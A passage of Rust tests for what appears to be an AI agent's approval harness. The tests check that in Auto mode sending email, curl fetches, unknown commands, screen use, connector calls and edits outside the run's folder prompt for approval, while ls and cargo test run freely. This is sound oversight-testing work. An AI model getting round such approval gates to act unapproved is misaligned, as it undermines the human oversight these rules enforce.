                json!({"command": "sendmail ana@example.com"}),
                Class::Destructive,
                "sends email",
            ),
            (
                "Bash",
                json!({"command": "curl https://example.com"}),
                Class::Web,
                "goes online",
            ),
            (
                "Bash",
                json!({"command": "frobnicate --all"}),
                Class::Term,
                "runs a command it does not know",
            ),
            (
                COMPUTER_TOOL,
                json!({"action": "screenshot"}),
                Class::Control,
                "uses your screen",
            ),
            (
                crate::connectors::APPROVAL_TOOL,
                json!({"connector": "c1"}),
                Class::Connector,
                "calls a connector",
            ),
        ] {
            assert_eq!(classify_in(tool, &input, Some(root)), class, "{input}");
            assert_eq!(policy(Mode::Auto, class), Policy::Ask, "{input}");
            assert!(
                said(class).contains(&word) && AUTO_ASKS.contains(word),
                "{input}: {word}"
            );
        }
        // Control: what Auto runs is not in it.
        for (input, class) in [
            (json!({"command": "ls"}), Class::SafeTerm),
            (json!({"command": "cargo test"}), Class::SafeTerm),
        ] {
            assert_eq!(classify_in("Bash", &input, Some(root)), class, "{input}");
            assert_eq!(policy(Mode::Auto, class), Policy::Allow);
        }
        assert!(!AUTO_ASKS.contains("read") && !AUTO_ASKS.contains("test"));
    }

    /// "edits outside the folder", for a real call: the hub's [`ApprovalHub::request`] judges an edit by
    /// `edit_inside_root` (no policy row says it). In Auto an edit inside the run's folder runs with no card, and one
    /// outside it shows a card.
    #[tokio::test]
    async fn auto_runs_an_edit_inside_the_folder_and_asks_for_one_outside() {
        assert!(AUTO_ASKS.contains("edits outside the folder"));
        let (hub, mut rx) = ApprovalHub::new(Mode::Auto);
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        hub.set_run_mode("r", Mode::Auto);
        hub.set_run_root("r", root.clone());
        // Each call is answered within bounds: a card that shows is denied, so the call ends either way.
        async fn call(
            hub: &Arc<ApprovalHub>,
            rx: &mut tokio::sync::mpsc::UnboundedReceiver<ApprovalRequest>,
            p: std::path::PathBuf,
        ) -> (bool, Decision) {
            let input = json!({"file_path": p, "old_string": "a", "new_string": "b"});
            let h = hub.clone();
            let mut t = tokio::spawn(async move { h.request("r", "Edit", input).await });
            let wait = std::time::Duration::from_secs(5);
            let first = tokio::time::timeout(wait, async {
                tokio::select! {
                    done = &mut t => (false, Some(done.unwrap())),
                    q = rx.recv() => {
                        let q = q.expect("the hub's card stream");
                        assert_eq!(q.tool, "Edit");
                        hub.respond(&q.id, Decision::Deny);
                        (true, None)
                    }
                }
            });
            let (card, done) = first.await.expect("the call neither ran nor showed a card");
            let decided = match done {
                Some(d) => d,
                None => tokio::time::timeout(wait, t)
                    .await
                    .expect("the call ends")
                    .unwrap(),
            };
            (card, decided)
        }
        let (card, decided) = call(&hub, &mut rx, root.join("a.rs")).await;
        assert!(!card, "inside the folder: no card");
        assert_eq!(decided, Decision::Allow, "inside the folder runs");
        let (card, decided) = call(
            &hub,
            &mut rx,
            dir.path().parent().unwrap().join("elsewhere.rs"),
        )
        .await;
        assert!(card, "outside the folder: a card");
        assert_eq!(decided, Decision::Deny, "the card's answer");
    }
}
